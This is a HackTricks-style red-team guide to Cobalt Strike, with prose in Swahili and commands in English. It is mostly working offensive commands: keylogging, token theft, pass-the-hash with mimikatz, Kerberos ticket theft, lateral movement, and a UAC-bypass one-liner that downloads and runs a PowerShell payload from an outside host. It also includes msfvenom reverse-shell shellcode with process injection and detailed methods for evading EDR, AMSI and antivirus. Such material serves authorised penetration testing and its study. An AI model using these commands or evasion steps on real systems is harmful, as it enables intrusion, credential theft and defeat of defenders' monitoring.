# Cobalt Strike

{{#include ../banners/hacktricks-training.md}}

### <span class="translation-source-anchor" id="listeners"></span>Wasikilizaji

### <span class="translation-source-anchor" id="c2-listeners"></span>Wasikilizaji wa C2

`Cobalt Strike -> Listeners -> Add/Edit` kisha unaweza kuchagua mahali pa kusikiliza, aina ya beacon ya kutumia (http, dns, smb...) na zaidi.

### <span class="translation-source-anchor" id="peer2peer-listeners"></span>Wasikilizaji wa Peer2Peer

Beacon za wasikilizaji hawa hazihitaji kuwasiliana moja kwa moja na C2; zinaweza kuwasiliana nayo kupitia beacon nyingine.

`Cobalt Strike -> Listeners -> Add/Edit` kisha unahitaji kuchagua beacon za TCP au SMB

* **Beacon ya TCP itaweka listener kwenye port iliyochaguliwa**. Ili kuunganisha kwenye beacon ya TCP, tumia amri `connect <ip> <port>` kutoka kwenye beacon nyingine
* **Beacon ya smb itasikiliza kwenye pipename yenye jina lililochaguliwa**. Ili kuunganisha kwenye beacon ya SMB, unahitaji kutumia amri `link [target] [pipe]`.

### <span class="translation-source-anchor" id="generate--host-payloads"></span>Tengeneza na Mwenyeji payloads

#### <span class="translation-source-anchor" id="generate-payloads-in-files"></span>Tengeneza payloads kwenye faili

`Attacks -> Packages ->`

* **`HTMLApplication`** kwa faili za HTA
* **`MS Office Macro`** kwa hati ya Office iliyo na macro
* **`Windows Executable`** kwa .exe, .dll au service .exe
* **`Windows Executable (S)`** kwa .exe, .dll au service .exe isiyo na hatua (**stageless**) (stageless ni bora kuliko staged, IoC chache)

#### <span class="translation-source-anchor" id="generate--host-payloads-1"></span>Tengeneza na Mwenyeji payloads

`Attacks -> Web Drive-by -> Scripted Web Delivery (S)` Hii itatengeneza script/executable ya kupakua beacon kutoka cobalt strike katika miundo kama vile: bitsadmin, exe, powershell na python

#### <span class="translation-source-anchor" id="host-payloads"></span>Weka Payloads kwenye Seva

Ikiwa tayari una faili unayotaka kuweka kwenye seva ya wavuti, nenda tu kwenye `Attacks -> Web Drive-by -> Host File` na uchague faili ya kuweka kwenye seva pamoja na usanidi wa seva ya wavuti.

### <span class="translation-source-anchor" id="beacon-options"></span>Chaguo za Beacon

<details>
<summary>Chaguo na amri za Beacon</summary>

```bash
# Execute local .NET binary
execute-assembly </path/to/executable.exe>
# Note that to load assemblies larger than 1MB, the 'tasks_max_size' property of the malleable profile needs to be modified.

# Screenshots
printscreen    # Take a single screenshot via PrintScr method
screenshot     # Take a single screenshot
screenwatch    # Take periodic screenshots of desktop
## Go to View -> Screenshots to see them

# keylogger
keylogger [pid] [x86|x64]
## View > Keystrokes to see the keys pressed

# portscan
portscan [pid] [arch] [targets] [ports] [arp|icmp|none] [max connections] # Inject portscan action inside another process
portscan [targets] [ports] [arp|icmp|none] [max connections]

# Powershell
## Import Powershell module
powershell-import C:\path\to\PowerView.ps1
powershell-import /root/Tools/PowerSploit/Privesc/PowerUp.ps1
powershell <just write powershell cmd here> # Uses the highest supported PowerShell version (not OPSEC-friendly)
powerpick <cmdlet> <args> # This creates a sacrificial process specified by spawnto, and injects UnmanagedPowerShell into it for better opsec (not logging)
powerpick Invoke-PrivescAudit | fl
psinject <pid> <arch> <commandlet> <arguments> # This injects UnmanagedPowerShell into the specified process to run the PowerShell cmdlet.


# User impersonation
## Token generation with creds
make_token [DOMAIN\user] [password] #Create token to impersonate a user in the network
ls \\computer_name\c$ # Try to use generated token to access C$ in a computer
rev2self # Stop using token generated with make_token
## The use of make_token generates event 4624: An account was successfully logged on.  This event is very common in a Windows domain, but can be narrowed down by filtering on the Logon Type.  As mentioned above, it uses LOGON32_LOGON_NEW_CREDENTIALS which is type 9.

# UAC Bypass
elevate svc-exe <listener>
elevate uac-token-duplication <listener>
runasadmin uac-cmstplua powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"

## Steal token from pid
## Like make_token but stealing the token from a process
steal_token [pid] # Also, this is useful for network actions, not local actions
## From the API documentation we know that this logon type "allows the caller to clone its current token". This is why the Beacon output says Impersonated <current_username> - it's impersonating our own cloned token.
ls \\computer_name\c$ # Try to use generated token to access C$ in a computer
rev2self # Stop using token from steal_token

## Launch process with nwe credentials
spawnas [domain\username] [password] [listener] #Do it from a directory with read access like: cd C:\
## Like make_token, this will generate Windows event 4624: An account was successfully logged on but with a logon type of 2 (LOGON32_LOGON_INTERACTIVE).  It will detail the calling user (TargetUserName) and the impersonated user (TargetOutboundUserName).

## Inject into process
inject [pid] [x64|x86] [listener]
## From an OpSec point of view: Don't perform cross-platform injection unless you really have to (e.g. x86 -> x64 or x64 -> x86).

## Pass the hash
## This modification process requires patching of LSASS memory which is a high-risk action, requires local admin privileges and not all that viable if Protected Process Light (PPL) is enabled.
pth [pid] [arch] [DOMAIN\user] [NTLM hash]
pth [DOMAIN\user] [NTLM hash]

## Pass the hash through mimikatz
mimikatz sekurlsa::pth /user:<username> /domain:<DOMAIN> /ntlm:<NTLM HASH> /run:"powershell -w hidden"
## Without /run, Mimikatz spawns cmd.exe; an interactive desktop user may see the shell (SYSTEM sessions are not normally visible)
steal_token <pid> #Steal token from process created by mimikatz

## Pass the ticket
## Request a ticket
execute-assembly /root/Tools/SharpCollection/Seatbelt.exe -group=system
execute-assembly C:\path\Rubeus.exe asktgt /user:<username> /domain:<domain> /aes256:<aes_keys> /nowrap /opsec
## Create a new logon session to use with the new ticket (to not overwrite the compromised one)
make_token <domain>\<username> DummyPass
## Write the ticket on the attacker machine from a PowerShell session and load it
[System.IO.File]::WriteAllBytes("C:\Users\Administrator\Desktop\jkingTGT.kirbi", [System.Convert]::FromBase64String("[...ticket...]"))
kerberos_ticket_use C:\Users\Administrator\Desktop\jkingTGT.kirbi

## Pass the ticket from SYSTEM
## Generate a new process with the ticket
execute-assembly C:\path\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:<AES KEY> /nowrap /opsec /createnetonly:C:\Windows\System32\cmd.exe
## Steal the token from that process
steal_token <pid>

## Extract ticket + Pass the ticket
### List tickets
execute-assembly C:\path\Rubeus.exe triage
### Dump an interesting ticket by LUID
execute-assembly C:\path\Rubeus.exe dump /service:krbtgt /luid:<luid> /nowrap
### Create new logon session, note luid and processid
execute-assembly C:\path\Rubeus.exe createnetonly /program:C:\Windows\System32\cmd.exe
### Insert ticket in generate logon session
execute-assembly C:\path\Rubeus.exe ptt /luid:0x92a8c /ticket:[...base64-ticket...]
### Finally, steal the token from that new process
steal_token <pid>

# Lateral Movement
## If a token was created it will be used
jump [method] [target] [listener]
## Methods:
## psexec                    x86   Use a service to run a Service EXE artifact
## psexec64                  x64   Use a service to run a Service EXE artifact
## psexec_psh                x86   Use a service to run a PowerShell one-liner
## winrm                     x86   Run a PowerShell script via WinRM
## winrm64                   x64   Run a PowerShell script via WinRM
## wmi_msbuild               x64   WMI lateral movement with an MSBuild inline C# task (OPSEC)


remote-exec [method] [target] [command] # remote-exec doesn't return output
## Methods:
## psexec                          Remote execute via Service Control Manager
## winrm                           Remote execute via WinRM (PowerShell)
## wmi                             Remote execute via WMI

## To execute a beacon with wmi (it isn't in the jump command) just upload the beacon and execute it
beacon> upload C:\Payloads\beacon-smb.exe
beacon> remote-exec wmi srv-1 C:\Windows\beacon-smb.exe


# Pass session to Metasploit - Through listener
## On the Metasploit host
msf6 > use exploit/multi/handler
msf6 exploit(multi/handler) > set payload windows/meterpreter/reverse_http
msf6 exploit(multi/handler) > set LHOST eth0
msf6 exploit(multi/handler) > set LPORT 8080
msf6 exploit(multi/handler) > exploit -j

## On cobalt: Listeners > Add and set the Payload to Foreign HTTP. Set the Host to 10.10.5.120, the Port to 8080 and click Save.
beacon> spawn metasploit
## You can only spawn x86 Meterpreter sessions with the foreign listener.

# Pass session to Metasploit - Through shellcode injection
## On metasploit host
msfvenom -p windows/x64/meterpreter_reverse_http LHOST=<IP> LPORT=<PORT> -f raw -o /tmp/msf.bin
## Run msfvenom and prepare the multi/handler listener

## Copy bin file to cobalt strike host
ps
shinject <pid> x64 C:\Payloads\msf.bin #Inject metasploit shellcode in a x64 process

# Pass metasploit session to cobalt strike
## Generate stageless Beacon shellcode: go to Attacks > Packages > Windows Executable (S), select the listener, choose Raw output, and enable the x64 payload.
## Use post/windows/manage/shellcode_inject in metasploit to inject the generated cobalt srike shellcode


# Pivoting
## Open a socks proxy in the teamserver
beacon> socks 1080

# SSH connection
beacon> ssh 10.10.17.12:22 username password
```

</details>

### <span class="translation-source-anchor" id="custom-implants--linux-beacons"></span>Implant za kawaida / Linux Beacons

- Agent maalum inahitaji tu kuwasiliana kwa kutumia itifaki ya HTTP/S ya Cobalt Strike Team Server (wasifu chaguomsingi wa malleable C2) ili kujisajili/kuwasiliana na kupokea kazi. Tekeleza URI/vichwa/usimbaji fiche wa metadata vilevile vilivyofafanuliwa kwenye wasifu ili kutumia tena UI ya Cobalt Strike kwa ajili ya kutuma kazi na kuonyesha matokeo.<sup>[[1]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>
- Aggressor Script (kwa mfano, `CustomBeacon.cna`) inaweza kufunika utengenezaji wa payload ya beacon isiyo ya Windows ili waendeshaji waweze kuchagua listener na kutengeneza payload za ELF moja kwa moja kutoka kwenye GUI.
- Mifano ya vidhibiti vya kazi za Linux vinavyoonyeshwa kwa Team Server: `sleep`, `cd`, `pwd`, `shell` (kutekeleza amri zozote), `ls`, `upload`, `download`, na `exit`. Hivi huunganishwa na vitambulisho vya kazi vinavyotarajiwa na Team Server, na lazima vitekelezwe upande wa seva ili kurudisha matokeo katika umbizo sahihi.
- Usaidizi wa BOF kwenye Linux unaweza kuongezwa kwa kupakia Beacon Object Files ndani ya mchakato kwa kutumia [ELFLoader ya TrustedSec](https://github.com/trustedsec/ELFLoader) (inasaidia pia BOF za mtindo wa Outflank), na kuruhusu post-exploitation ya moduli kutekelezwa ndani ya muktadha/haki za implant bila kuanzisha michakato mipya.<sup>[[2]](#references)[[3]](#references)</sup>
  Kwa maelezo kuhusu umbizo la loader ya Linux na tahadhari za mipaka ya michakato, pamoja na mfano tofauti wa kutuma kazi za BOF, tazama [Miundo ya loader ya Linux BOF na mipaka ya michakato](../linux-hardening/post-exploitation/linux-fileless-execution.md#linux-bof-loader-formats-and-process-boundaries).
- Pachika kidhibiti cha SOCKS kwenye beacon maalum ili kudumisha uwezo sawa wa kufanya pivot kama Windows Beacons: mwendeshaji anapoendesha `socks <port>`, implant inapaswa kufungua proksi ya ndani ili kuelekeza zana za mwendeshaji kupitia seva pangishi ya Linux iliyoathiriwa kwenda kwenye mitandao ya ndani.

## Opsec

### Execute-Assembly

**`execute-assembly`** hutumia **mchakato wa kujitolea** kwa kutumia udungaji wa mchakato wa mbali ili kutekeleza programu iliyobainishwa. Hii huacha dalili nyingi sana, kwa kuwa ili kudunga ndani ya mchakato hutumika Win APIs fulani ambazo kila EDR hukagua. Hata hivyo, kuna zana maalum zinazoweza kutumika kupakia kitu ndani ya mchakato huohuo:

- [https://github.com/anthemtotheego/InlineExecute-Assembly](https://github.com/anthemtotheego/InlineExecute-Assembly)
- [https://github.com/kyleavery/inject-assembly](https://github.com/kyleavery/inject-assembly)
- Katika Cobalt Strike unaweza pia kutumia BOF (Beacon Object Files): [https://github.com/CCob/BOF.NET](https://github.com/CCob/BOF.NET)

Aggressor Script `https://github.com/outflanknl/HelpColor` itaunda amri ya `helpx` katika Cobalt Strike, ambayo itaweka rangi kwenye amri kuonyesha kama ni BOF (kijani), kama ni Frok&Run (njano) na kadhalika, au kama ni ProcessExecution, injection au kadhalika (nyekundu). Hii husaidia kujua ni amri zipi zinafichika zaidi.

### <span class="translation-source-anchor" id="modern-in-process-post-execution"></span>Utekelezaji wa kisasa wa post-execution ndani ya mchakato

Matoleo ya hivi karibuni yanaongeza njia mbili mbadala pale ambapo COFF BOF ya kawaida ina vizuizi vingi mno:

- **Beacon Interpreter** hukompaili C kwenye Team Server kuwa bytecode ya kati na kuitekeleza kwenye VM iliyopachikwa ndani ya Beacon. Bytecode hubaki kuwa data badala ya msimbo wa utekelezaji asilia, hivyo huepusha mgao wa ziada wa kumbukumbu inayotekelezeka na mabadiliko ya ruhusa kutoka RW kwenda RX ambayo kwa kawaida huhitajika ili kupakia BOF. Script zinaweza kuingiza Beacon API na kutangaza prototypes za Dynamic Function Resolution (DFR) za mtindo wa BOF.
- **BOF-PE** hupakia EXE au DLL kamili ndani ya Beacon ya sasa. Umbizo hili linaunga mkono imports za kawaida za PE, ushughulikiaji wa makosa ya kipekee, C++ pana zaidi na maktaba za nje huku likihifadhi Beacon API. Hili ni zito zaidi kuliko COFF BOF ndogo, kwa hiyo lichague tu pale ambapo runtime ya ziada ina manufaa.

```bash
# Compile a C script on the Team Server and execute its bytecode
beacon-interpreter /path/to/script.c

# Execute a BOF-PE in the current Beacon
inline-execute-pe /path/to/tool.x64.exe
```

Mbinu hizi hupunguza ishara zinazohusiana na loader, si telemetry inayotokana na vitendo vya script au miito ya Windows API.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="act-as-the-user"></span>Tenda kama mtumiaji

Unaweza kuangalia matukio kama `Seatbelt.exe LogonEvents ExplicitLogonEvents PoweredOnEvents`: 

- Security EID 4624 - Kagua logon zote shirikishi ili kujua saa za kawaida za kazi.
- System EID 12,13 - Kagua mara ngapi mfumo hufungwa/huanzishwa/huwekwa katika hali ya usingizi.
- Security EID 4624/4625 - Kagua majaribio ya NTLM yanayoingia, halali na yasiyo halali.
- Security EID 4648 - Tukio hili huundwa wakati vitambulisho vya kuingia vilivyo katika maandishi wazi vinapotumika kuingia. Ikiwa mchakato ulilisababisha, huenda binary ina vitambulisho hivyo katika maandishi wazi ndani ya faili ya usanidi au ndani ya msimbo.

Unapotumia `jump` kutoka Cobalt Strike, ni bora kutumia mbinu ya `wmi_msbuild` ili kufanya mchakato mpya uonekane halali zaidi.

### <span class="translation-source-anchor" id="use-computer-accounts"></span>Tumia akaunti za kompyuta

Ni kawaida kwa watetezi kuangalia tabia zisizo za kawaida zinazotokana na watumiaji na **kuwatenga akaunti za huduma na akaunti za kompyuta kama `*$` katika ufuatiliaji wao**. Unaweza kutumia akaunti hizi kutekeleza harakati za upande hadi upande au kupandisha kiwango cha haki.

### <span class="translation-source-anchor" id="use-stageless-payloads"></span>Tumia payload zisizo na hatua

Payload zisizo na hatua hazina kelele nyingi kama zile zenye hatua kwa sababu hazihitaji kupakua hatua ya pili kutoka kwa seva ya C2. Hii ina maana kwamba hazizalishi trafiki yoyote ya mtandao baada ya muunganisho wa awali, hivyo uwezekano wa kutambuliwa na ulinzi unaotegemea mtandao huwa mdogo.

### <span class="translation-source-anchor" id="tokens--token-store"></span>Tokeni na Hifadhi ya Tokeni

Kuwa mwangalifu unapoiba au kuzalisha tokeni kwa sababu EDR inaweza kuorodhesha tokeni za thread na kugundua **tokeni ya mtumiaji mwingine** au hata SYSTEM ndani ya mchakato.

Hii inaruhusu kuhifadhi tokeni **kwa kila beacon**, hivyo hakuna haja ya kuiba tokeni ileile tena na tena. Hii ni muhimu kwa harakati za upande hadi upande au unapohitaji kutumia tokeni iliyoibwa mara nyingi:

- `token-store steal <pid>`
- `token-store steal-and-use <pid>`
- token-store show
- `token-store use <id>`
- `token-store remove <id>`
- token-store remove-all

Unapohamia upande mwingine, kwa kawaida ni bora **kuiba tokeni badala ya kuzalisha mpya** au kutekeleza shambulio la pass-the-hash.

### <span class="translation-source-anchor" id="guardrails"></span>Vizuizi vya usalama

Cobalt Strike ina kipengele kinachoitwa **Guardrails** kinachosaidia kuzuia matumizi ya amri au vitendo fulani ambavyo watetezi wanaweza kugundua. Guardrails zinaweza kusanidiwa kuzuia amri mahususi, kama vile `make_token`, `jump`, `remote-exec`, na nyinginezo ambazo hutumiwa sana kwa harakati za upande hadi upande au kupandisha kiwango cha haki.

Aidha, repo [https://github.com/Arvanaghi/CheckPlease/wiki/System-Related-Checks](https://github.com/Arvanaghi/CheckPlease/wiki/System-Related-Checks) pia ina baadhi ya ukaguzi na mawazo unayoweza kuzingatia kabla ya kutekeleza payload.

### <span class="translation-source-anchor" id="tickets-encryption"></span>Usimbaji fiche wa tiketi

Katika AD, kuwa mwangalifu na usimbaji fiche wa tiketi. Kwa chaguomsingi, baadhi ya zana zitatumia usimbaji fiche wa RC4 kwa tiketi za Kerberos, ambao si salama kama usimbaji fiche wa AES, na kwa chaguomsingi mazingira yaliyosasishwa yatatumia AES. Hili linaweza kugunduliwa na watetezi wanaofuatilia algoriti dhaifu za usimbaji fiche.

### <span class="translation-source-anchor" id="avoid-defaults"></span>Epuka Mipangilio Chaguomsingi

Unapotumia Cobalt Stricke, kwa chaguomsingi mabomba ya SMB yatakuwa na majina `msagent_####` na `"status_####`. Badilisha majina hayo. Inawezekana kuangalia majina ya mabomba yaliyopo kutoka Cobal Strike kwa amri: `ls \\.\pipe\`

Aidha, katika vipindi vya SSH bomba linaloitwa `\\.\pipe\postex_ssh_####` huundwa. Libadilishe kwa `set ssh_pipename "<new_name>";`.

Pia katika shambulio la unyonyaji wa poext, mabomba ya `\\.\pipe\postex_####` yanaweza kubadilishwa kwa `set pipename "<new_name>"`.

Katika profaili za Cobalt Strike unaweza pia kubadilisha vitu kama vile:

- Kuepuka kutumia `rwx`
- Jinsi tabia ya uingizaji wa mchakato inavyofanya kazi (ni API zipi zitatumika) katika bloku ya `process-inject {...}`
- Jinsi "fork and run" inavyofanya kazi katika bloku ya `post-ex {…}`
- Muda wa kusubiri
- Ukubwa wa juu wa binary zitakazopakiwa kwenye kumbukumbu
- Alama ya kumbukumbu na maudhui ya DLL kwa bloku ya `stage {...}`
- Trafiki ya mtandao

### <span class="translation-source-anchor" id="sleepmask-and-beacongate"></span>Sleepmask na BeaconGate

Sleepmask hubadilisha Beacon na mgao wake wa heap unaofuatiliwa inapokuwa katika hali ya kutofanya kazi, kisha huzirejesha kwa ajili ya utekelezaji wa kazi. Matoleo ya sasa yana chaguomsingi la kukwepa utambuzi, lakini Sleepmask BOF maalum bado zina manufaa wakati mpangilio wa kumbukumbu, mgao au mahitaji ya call stack yanapotofautiana. Kuanzia toleo la 4.13, Sleepmask chaguomsingi pia huhadaa anwani ya kurudi kwa API zinazotumwa kupitia BeaconGate.<sup>[[8]](#references)</sup>

**BeaconGate** hupanua muundo huu zaidi ya `Sleep`: miito teule ya WinAPI huwakilishwa kama miundo ya `FUNCTION_CALL` na kutumwa kwa Sleepmask BOF, ambayo inaweza kuficha Beacon wakati wa kutekeleza mwito huo. Profaili inaweza kuweka lango kwa kundi (`Comms`, `Core`, `Cleanup` au `All`) au kwa API mahususi pekee:<sup>[[9]](#references)</sup>

```text
stage {
    set sleep_mask "true";
    set syscall_method "Indirect";

    beacon_gate {
        VirtualAlloc;       # Routed through BeaconGate
        VirtualAllocEx;
        InternetConnectA;
    }
}
```

Kwa API iliyoorodheshwa chini ya `beacon_gate`, gate hutangulizwa kuliko `syscall_method`; API ambazo hazijaorodheshwa bado zinaweza kutumia mbinu ya syscall iliyosanidiwa. `beacon_gate disable` na `beacon_gate enable` huwasha na kuzima kipengele wakati wa utekelezaji. Epuka kuwasha `All` bila kufikiri: amri kama `ps` huita `OpenProcess`/`CloseHandle` mara kwa mara na zinaweza kusababisha ongezeko kubwa la CPU kila mwito unapoficha na kufichua Beacon. Sleepmask-VS hutoa hali za Beacon/Sleepmask zilizoigwa kwa ajili ya kutatua hitilafu za gates maalum bila kuzijaribu mara kwa mara kupitia implant inayotumika.<sup>[[9]](#references)</sup>

### <span class="translation-source-anchor" id="noisy-proc-injections"></span>Injections za proc zenye kelele nyingi

Kuingiza code kwenye mchakato kwa kawaida huwa na kelele nyingi sana, kwa sababu **kwa kawaida hakuna mchakato wa kawaida unaofanya kitendo hiki na kwa sababu njia za kufanya hivi ni chache sana**. Kwa hiyo, mifumo ya ugunduzi inayotegemea tabia inaweza kugundua kitendo hiki. Zaidi ya hayo, EDR zinaweza pia kugundua hili kwa kuchanganua mtandao kutafuta **threads zilizo na code ambayo haipo kwenye diski** (ingawa michakato kama vile vivinjari vinavyotumia JIT huwa na hili mara nyingi). Mfano: [https://gist.github.com/jaredcatkinson/23905d34537ce4b5b1818c3e6405c1d2](https://gist.github.com/jaredcatkinson/23905d34537ce4b5b1818c3e6405c1d2)

### <span class="translation-source-anchor" id="spawnas--pid-and-ppid-relationships"></span>Spawnas | Mahusiano ya PID na PPID

Unapozalisha mchakato mpya, ni muhimu **kudumisha uhusiano wa kawaida wa mzazi na mtoto** kati ya michakato ili kuepuka kugunduliwa. Ikiwa svchost.exec inaendesha iexplorer.exe, itaonekana kuwa na shaka, kwa kuwa svchost.exe si mzazi wa iexplorer.exe katika mazingira ya kawaida ya Windows.

Beacon mpya inapozalishwa katika Cobalt Strike, kwa chaguomsingi mchakato unaotumia **`rundll32.exe`** huundwa ili kuendesha listener mpya. Hili si jambo la kujificha sana na EDR zinaweza kuligundua kwa urahisi. Zaidi ya hayo, `rundll32.exe` huendeshwa bila args zozote, jambo linaloufanya uwe na shaka zaidi.

Kwa amri ifuatayo ya Cobalt Strike, unaweza kubainisha mchakato tofauti wa kuzalisha beacon mpya, na hivyo kufanya iwe vigumu zaidi kugunduliwa:

```bash
spawnto x86 svchost.exe
```

Unaweza pia kubadilisha mipangilio hii **`spawnto_x86` na `spawnto_x64`** kwenye profile.

### <span class="translation-source-anchor" id="proxying-attackers-traffic"></span>Kupitisha trafiki ya washambuliaji kupitia proksi

Wakati mwingine washambuliaji watahitaji kuweza kuendesha zana kwenye mashine za karibu, hata kwenye mashine za Linux, na kuelekeza trafiki ya waathiriwa kwenye zana hiyo (kwa mfano, NTLM relay).

Zaidi ya hayo, wakati mwingine kwa shambulio la pass-the.hash au pass-the-ticket, ni vigumu zaidi kugundulika kwa mshambuliaji **kuongeza hash au ticket hii kwenye mchakato wake wa LSASS wa ndani** kisha kuendelea na shambulio kutoka hapo badala ya kurekebisha mchakato wa LSASS wa mashine ya mwathiriwa.

Hata hivyo, unahitaji kuwa **mwangalifu na trafiki inayozalishwa**, kwani unaweza kuwa unatuma trafiki isiyo ya kawaida (kerberos?) kutoka kwenye mchakato wa backdoor yako. Kwa hili, unaweza kuhamia kwenye mchakato wa kivinjari (ingawa unaweza kugundulika ukijidunga kwenye mchakato, kwa hiyo fikiria njia ya kufanya hivyo kwa siri).


### <span class="translation-source-anchor" id="avoiding-avs"></span>Kuepuka AV

#### <span class="translation-source-anchor" id="avamsietw-bypass"></span>Kukwepa AV/AMSI/ETW

Angalia ukurasa:


{{#ref}}
av-bypass.md
{{#endref}}


#### Artifact Kit

Kwa kawaida, katika `/opt/cobaltstrike/artifact-kit` unaweza kupata msimbo na violezo vilivyokompailiwa awali (katika `/src-common`) vya payloads ambazo cobalt strike itatumia kutengeneza beacon za binary.

Kwa kutumia [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck) pamoja na backdoor iliyozalishwa (au tu kiolezo kilichokompailiwa), unaweza kubaini kinachosababisha defender kutoa tahadhari. Kwa kawaida huwa ni mfuatano wa herufi. Kwa hiyo, unaweza tu kurekebisha msimbo unaozalisha backdoor ili mfuatano huo usionekane kwenye binary ya mwisho.

Baada ya kurekebisha msimbo, endesha tu `./build.sh` kutoka kwenye saraka hiyo hiyo na unakili folda ya `dist-pipe/` kwenye mteja wa Windows katika `C:\Tools\cobaltstrike\ArtifactKit`.

```
pscp -r root@kali:/opt/cobaltstrike/artifact-kit/dist-pipe .
```

Usisahau kupakia script kali `dist-pipe\artifact.cna` ili kuashiria kwa Cobalt Strike itumie rasilimali kutoka kwenye diski tunazotaka badala ya zile zilizopakiwa.

#### <span class="translation-source-anchor" id="resource-kit"></span>Seti ya Rasilimali

Folda ya ResourceKit ina violezo vya payload za Cobalt Strike zinazotegemea script, ikijumuisha PowerShell, VBA na HTA.

Kwa kutumia [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck) pamoja na violezo hivyo, unaweza kubaini ni nini ambacho defender (AMSI katika hali hii) hapendi na kukirekebisha:

```
.\ThreatCheck.exe -e AMSI -f .\cobaltstrike\ResourceKit\template.x64.ps1
```

Kwa kurekebisha mistari iliyotambuliwa, mtu anaweza kutengeneza template ambayo haitagunduliwa.

Usisahau kupakia script kali `ResourceKit\resources.cna` ili kuiambia Cobalt Strike itumie rasilimali zilizo kwenye diski tunazotaka, badala ya zile zilizopakiwa.

#### <span class="translation-source-anchor" id="function-hooks--syscall"></span>Uwekaji wa hooks kwenye function | Syscall

Kuweka hooks kwenye function ni njia ya kawaida sana inayotumiwa na ERDs kutambua shughuli hasidi. Cobalt Strike hukuruhusu kukwepa hooks hizi kwa kutumia **syscalls** badala ya miito ya kawaida ya Windows API kwa kutumia usanidi wa **`None`**, au kutumia toleo la `Nt*` la function kwa mpangilio wa **`Direct`**, au kuruka tu function ya `Nt*` kwa kutumia chaguo la **`Indirect`** katika wasifu wa malleable. Kulingana na mfumo, chaguo moja linaweza kuwa fiche zaidi kuliko jingine.

Hili linaweza kuwekwa kwenye wasifu au kwa kutumia amri ya **`syscall-method`**

 Hata hivyo, hili pia linaweza kuwa na kelele.

Mojawapo ya chaguo zinazotolewa na Cobalt Strike za kukwepa hooks za function ni kuondoa hooks hizo kwa kutumia: [**unhook-bof**](https://github.com/Cobalt-Strike/unhook-bof).

Unaweza pia kuangalia ni function zipi zimewekewa hooks kwa kutumia [**https://github.com/Mr-Un1k0d3r/EDRs**](https://github.com/Mr-Un1k0d3r/EDRs) au [**https://github.com/matterpreter/OffensiveCSharp/tree/master/HookDetector**](https://github.com/matterpreter/OffensiveCSharp/tree/master/HookDetector)




<details>
<summary>Amri mbalimbali za Cobalt Strike</summary>

```bash
cd C:\Tools\neo4j\bin
neo4j.bat console
http://localhost:7474/ --> Change password
execute-assembly C:\Tools\SharpHound3\SharpHound3\bin\Debug\SharpHound.exe -c All -d DOMAIN.LOCAL



# Change powershell
C:\Tools\cobaltstrike\ResourceKit
template.x64.ps1
# Change $var_code -> $polop
# $x --> $ar
cobalt strike --> script manager --> Load --> Cargar C:\Tools\cobaltstrike\ResourceKit\resources.cna

#artifact kit
cd  C:\Tools\cobaltstrike\ArtifactKit
pscp -r root@kali:/opt/cobaltstrike/artifact-kit/dist-pipe .


```

</details>



## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Cobalt Strike Linux Beacon (PoC ya implant maalum)](https://github.com/EricEsquivel/CobaltStrike-Linux-Beacon)
- [2] [TrustedSec ELFLoader na Linux BOFs](https://github.com/trustedsec/ELFLoader)
- [3] [Kiolezo cha Outflank nix BOF](https://github.com/outflanknl/nix_bof_template)
- [4] [Uchambuzi wa Unit42 kuhusu usimbaji fiche wa metadata ya Cobalt Strike](https://unit42.paloaltonetworks.com/cobalt-strike-metadata-encryption-decryption/)
- [5] [Shajara ya SANS ISC kuhusu trafiki ya Cobalt Strike](https://isc.sans.edu/diary/27968)
- [6] [cs-decrypt-metadata-py](https://blog.didierstevens.com/2021/10/22/new-tool-cs-decrypt-metadata-py/)
- [7] [SentinelOne CobaltStrikeParser](https://github.com/Sentinel-One/CobaltStrikeParser)
- [8] [Cobalt Strike 4.13: Imepotea Katika Tafsiri](https://www.cobaltstrike.com/blog/cobalt-strike-413-lost-in-translation)
- [9] [Cobalt Strike 4.10: Kupitia BeaconGate](https://www.cobaltstrike.com/blog/cobalt-strike-410-through-the-beacongate?p=6046)
{{#include ../banners/hacktricks-training.md}}
